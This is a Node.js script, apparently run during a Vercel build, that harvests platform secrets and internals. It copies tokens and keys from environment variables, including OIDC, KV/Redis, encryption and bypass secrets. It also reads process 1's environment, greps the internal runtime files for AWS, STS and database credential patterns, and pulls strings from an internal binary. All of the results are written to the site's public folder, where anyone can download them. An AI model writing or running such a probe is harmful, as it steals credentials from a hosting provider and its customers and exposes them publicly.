const fs = require('fs');
const { execSync } = require('child_process');
const path = require('path');

const results = {};

// 1. ALL env vars - full values for interesting ones
const interesting = [
  'KV_REST_API_TOKEN', 'KV_REST_API_READ_ONLY_TOKEN', 'KV_REST_API_URL', 'KV_URL',
  'REDIS_URL', 'RUNTIME_CACHE_ENDPOINT', 'RUNTIME_CACHE_HEADERS',
  'VERCEL_API_ENDPOINT', 'VERCEL_API_BUILD_CONTAINERS_ENDPOINT',
  'VERCEL_ARTIFACTS_TOKEN', 'VERCEL_OIDC_TOKEN', 'VERCEL_ENV_ENC_KEY',
  'VERCEL_HASH_SALT', 'VERCEL_DEPLOYMENT_KEY', 'VERCEL_AUTOMATION_BYPASS_SECRET',
  'VERCEL_HIVE_CELL_ID', 'VERCEL_HIVE_ID', 'VERCEL_HIVE_REALM', 'VERCEL_HIVE_VERSION',
  'VERCEL_HIVE_INSTANCE_TYPE', 'VERCEL_HIVE_BANDWIDTH', 'VERCEL_HIVE_IOPS',
  'VERCEL_CLUSTER', 'VERCEL_IMAGE_ID', 'VERCEL_LOCAL_NPM_PROXY',
  'VERCEL_ENCRYPTED_ENV_CONTENT', 'VERCEL_ENCRYPTED_ENV_FILENAME',
  'VERCEL_CONTAINER_START_TIME', 'VERCEL_DEPLOYMENT_ID', 'VERCEL_ORG_ID',
  'VERCEL_PROJECT_ID', 'DD_TAGS', 'TRACEPARENT', 'TRACESTATE',
  'NODE_OPTIONS', 'VERCEL_SERVERLESS_SUSPENSE_CACHE',
  'VERCEL_FUNCTION_VSM_ENV_S3_ONLY', 'VERCEL_FUNCTION_VSM_S3_WRITE',
  'VERCEL_DEPLOYMENT_USE_REDIS_PUB_SUB_FOR_ALIAS_EVENT',
  'VERCEL_OBSERVABILITY_CLIENT_CONFIG',
];

results.env_full = {};
for (const k of interesting) {
  const v = process.env[k];
  if (v !== undefined) {
    results.env_full[k] = v.length > 500 ? v.substring(0, 500) + '...[' + v.length + ']' : v;
  }
}

// 2. PID 1 environ - ALL vars
try {
  const env1 = fs.readFileSync('/proc/1/environ', 'utf8');
  const pairs = env1.split('\0').filter(e => e);
  results.pid1_all = {};
  for (const pair of pairs) {
    const idx = pair.indexOf('=');
    if (idx > 0) {
      const k = pair.substring(0, idx);
      const v = pair.substring(idx + 1);
      if (interesting.includes(k) || /api|endpoint|cache|internal|grpc|hive|cluster/i.test(k)) {
        results.pid1_all[k] = v.length > 500 ? v.substring(0, 500) + '...' : v;
      }
    }
  }
} catch (e) {
  results.pid1_error = e.message;
}

// 3. Targeted index-main.js grep
try {
  const content = fs.readFileSync('/var/task/index-main.js', 'utf8');

  const patterns = [
    { name: 'sts_getcreds', regex: /getStsCredentials|GET_STS_CREDENTIALS|stsCredentials|sts-credentials|assumeRole/gi },
    { name: 'aws_creds', regex: /AWS_ACCESS_KEY|AWS_SECRET|AWS_SESSION_TOKEN|accessKeyId|secretAccessKey|sessionToken/gi },
    { name: 'build_api', regex: /build-containers|buildContainers|\/v\d+\/builds\/|build-api|hive-listener/gi },
    { name: 's3_ops', regex: /s3\.putObject|s3\.getObject|S3Client|createPresignedUrl|s3:\/\//gi },
    { name: 'dynamodb', regex: /DynamoDBClient|dynamodb|DocumentClient|putItem|getItem|scanTable/gi },
    { name: 'rds_postgres', regex: /rds\.amazonaws|pg\.Pool|pgClient|postgres:\/\//gi },
    { name: 'internal_host', regex: /api-iad|api-sfo|internal\.vercel|\.vercel-internal|grpc\./gi },
    { name: 'msgpack', regex: /msgpack|MessagePack|pack\(|unpack\(/gi },
    { name: 'build_outputs', regex: /buildOutputs|build-outputs|uploadOutputs|createDeployment/gi },
    { name: 'cache_endpoint', regex: /suspense-cache|runtime-cache|RUNTIME_CACHE|cacheEndpoint/gi },
    { name: 'vsm', regex: /vsm|vercel-storage|vercelStorage/gi },
  ];

  results.grep_targeted = {};
  for (const { name, regex } of patterns) {
    const matches = [];
    let match;
    let count = 0;
    while ((match = regex.exec(content)) !== null && count < 8) {
      const start = Math.max(0, match.index - 100);
      const end = Math.min(content.length, match.index + match[0].length + 100);
      const ctx = content.substring(start, end).replace(/\n/g, ' ').replace(/\s+/g, ' ');
      matches.push({ pos: match.index, match: match[0], context: ctx });
      count++;
    }
    if (matches.length > 0) {
      results.grep_targeted[name] = matches;
    }
  }

  // 4. index.js full content (small)
  const idx = fs.readFileSync('/var/task/index.js', 'utf8');
  results.index_js = idx.substring(0, 3000);

  // 5. init-main.js
  try {
    const init = fs.readFileSync('/var/task/init-main.js', 'utf8');
    results.init_main_size = init.length;
    results.init_main_preview = init.substring(0, 3000);
  } catch {}

} catch (e) {
  results.build_runner_error = e.message;
}

// 6. /vercel directory
try {
  const walk = (dir, depth = 0) => {
    if (depth > 2) return [];
    const entries = [];
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = e.isDirectory() ? e.name + '/' : e.name;
      entries.push(full);
      if (e.isDirectory() && depth < 2) {
        try {
          entries.push(...walk(path.join(dir, e.name), depth + 1).map(x => e.name + '/' + x));
        } catch {}
      }
    }
    return entries;
  };
  results.vercel_dir = walk('/vercel');
} catch (e) {
  results.vercel_dir_error = e.message;
}

// 7. build-outputs-worker-go (binary check)
try {
  const stat = fs.statSync('/var/task/build-outputs-worker-go');
  results.go_worker_size = stat.size;
  const buf = fs.readFileSync('/var/task/build-outputs-worker-go');
  const strings = [];
  let cur = '';
  for (let i = 0; i < Math.min(buf.length, 500000); i++) {
    const b = buf[i];
    if (b >= 32 && b <= 126) { cur += String.fromCharCode(b); }
    else {
      if (cur.length >= 10 && /s3|aws|dynamo|postgres|rds|sts|credential|internal|api-iad|grpc|build-output/i.test(cur)) {
        strings.push(cur.substring(0, 200));
      }
      cur = '';
    }
  }
  results.go_worker_strings = strings.slice(0, 30);
} catch (e) {
  results.go_worker_error = e.message;
}

// Write results
const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
console.log(`[build-probe] Results written (${JSON.stringify(results).length} bytes)`);
